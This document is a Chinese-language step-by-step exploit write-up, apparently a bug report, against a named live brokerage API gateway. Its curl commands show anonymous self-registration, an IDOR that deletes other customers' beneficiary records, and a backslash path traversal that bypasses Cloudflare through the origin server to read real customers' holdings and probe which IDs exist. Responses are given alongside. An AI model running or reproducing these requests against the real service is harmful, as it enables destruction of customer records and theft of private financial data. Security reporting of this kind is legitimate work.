# gateway-api DELETE /business-beneficiary/{beneficiaryId} 对象级归属校验缺失（写越权 / IDOR）

## 0. 前置条件
- 目标 `https://gateway-api.invertironline.com` 可达（Cloudflare 前置；网关本身很慢，单请求可达数秒）。
- **零既有账号**：只需两个不同的未注册邮箱，走 `/business-account/register?api-version=1` 自助注册即签发 RS256 令牌（无邮箱验证、无人机校验，`sub` 递增）。
- 本机挂系统代理 / Clash fake-ip 时必须 `curl --noproxy '*'`（Python 用 `requests.Session().trust_env=False`），否则会拿到代理页造成的假 200 —— 本类第一误报源。
- 限速 ≥3.5s/请求，超时给足。

## 1. 取两枚互相独立的匿名令牌
```bash
reg() { # $1 = email
  curl -sk --noproxy '*' -X POST \
    'https://gateway-api.invertironline.com/business-account/register?api-version=1' \
    -H 'Content-Type: application/json' \
    -d "{\"email\":\"$1\",\"password\":\"<REDACTED>\",\"origen\":1,\"version\":1}"
}
reg "qa-a-<ts>@example-openmail.cc"   # → 200/约1.5KB，取 access_token
reg "qa-b-<ts>@example-openmail.cc"   # → 另一枚，sub 必须不同
```
判据：两枚令牌的 JWT `sub` 不同（本环境实测为 4486622 / 4486623 一类递增整数）。

## 2. A 创建自己的受益人对象
```bash
curl -sk --noproxy '*' -X POST \
  'https://gateway-api.invertironline.com/business-beneficiary?api-version=1' \
  -H "Authorization: Bearer $TOKA" -H 'Content-Type: application/json' \
  -d '{"cuitCuil":"20405136121","firstName":"TSTA","lastName":"QA",
       "businessName":"TSTA SA","personType":2,"percentage":10,
       "street":"QA Calle","streetNumber":123,"city":1,"state":1,"zipCode":1000}'
# → 200 {"status":200,"messages":["Success"]}
```
再用 `GET /business-beneficiary?api-version=1`（Bearer=A）取回自增的 `beneficiaryId`。
下游实际是 `onb-ms-onboarding-api` 的 `/api/v1/Beneficiario/Insertar`。

## 3. 基线：列表按令牌客户作用域隔离
```
GET .../business-beneficiary  (Bearer=A) → 200 [{"beneficiaryId":<ID>, ...}]
GET .../business-beneficiary  (Bearer=B) → 200 []
```

## 4. 越权删除
```bash
curl -sk --noproxy '*' -X DELETE \
  "https://gateway-api.invertironline.com/business-beneficiary/<ID>?api-version=1" \
  -H "Authorization: Bearer $TOKB"
# → HTTP 200，37B：{"status":200,"messages":["Success"]}
```

## 5. 判据（关键：必须回读，不能只看状态码）
```
GET .../business-beneficiary  (Bearer=A) → 200 2B []
```
删除前是 1 条、删除后归零 ⇒ **跨客户删除成立**。
反向再做一遍（B 建 → A 删 → B 回读归零），排除列表串号等误判。

## 6. 对照实验（排除误报，必做）
- **删不存在的 id**：`DELETE /business-beneficiary/999999999`（Bearer=B）同样回 `200 Success`，但 A 的列表不变 ⇒ 200 只是无条件成功文案，真正判据是「删除后原主人回读减少」。
- **同族 PUT**：`PUT /business-beneficiary`（Bearer=B，body 里 `beneficiaryId` 填 A 的对象）→ `500 "Sequence contains no matching element"` ⇒ PUT 是按令牌客户作用域校验的，**只有 DELETE 这一条写操作丢了归属校验**。

## 7. 失败时的常见原因
- 响应是 HTML / `Attention Required! | Cloudflare` / 非 JSON 的 200 → 走了代理，加 `--noproxy '*'`。
- 401 → 令牌过期（约 15 分钟），重新注册。
- DELETE 回 404/500 但列表未变 → id 已不存在或下游异常，换对象重试。
- 写操作只用自建对象；删除不可恢复，**不要对真实客户 id 动手**。

## 8. 影响
匿名注册者可按自增小整数 id 批量删除生产环境真实客户的受益人记录（business-account 开户 / 资金受益人对象），属可破坏性的资金/资产类写越权。

---

# 附：同网关 /holdings/assets/{symbol}/... 的 decode-then-concat 路径穿越 → 跨客户持仓越权读

同一网关的 `/holdings/assets/{symbol}/{market}/available/{term}` 会把 `{symbol}` 原样解码后拼进下游 URL；用 `..%5C` 反斜杠（下游 .NET 微服务把 `\` 归一化为 `/`）可把下游请求改写成 `tenencia-cliente-api` 的内部路径。该内部微服务**不校验令牌归属**：持任意匿名 register 令牌即可用别人的 customerId 读到真实持仓。

```bash
# 直连源站 ALB，绕过 Cloudflare；--resolve 把域名指到目标源站 IP
TOK=<匿名注册令牌>; ORIGIN=<目标源站 ALB IP>
GET https://gateway-api.invertironline.com/holdings/assets/..%5C..%5C..%5C..%5C..%5CTenenciasTitulos%5Ccustomers%5C<OTHER_CUSTOMER_ID>%5Cassets%5C<SYMBOL>%5CBCBA%5Cavailable%5CT0%3Fx/BCBA/available/T0?api-version=1
   -H "Authorization: Bearer $TOK" --resolve gateway-api.invertironline.com:443:$ORIGIN
# → 200 {"disponible":1.0000} / {"disponible":5.0000}（真实客户持仓，非我方）
# 换成自己令牌的 sub 或不存在的 id → 200 {"disponible":0.0000}
```

- **Saldo 存在性 oracle**：`..%5C..%5C..%5C..%5C..%5CSaldo%5C<ID>%3Fx` → 真实客户 id 回 `200 {"disponible":...}`，不存在 id 回 `500 "Sequence contains no elements"`。
- 判据三件套：他人 id 有非零持仓 + 我方 id 与不存在 id 均为 0 + 错误详情里回显真实下游 URL（`https://tenencia-cliente-api.invertironline.com/...`）。
- 前置：必须有源站 IP 才能稳定绕 CF（该穿越在边缘路径归一化下不总成立）；同样限速、同样 `--noproxy '*'`。只读，不触碰真实客户的资金操作。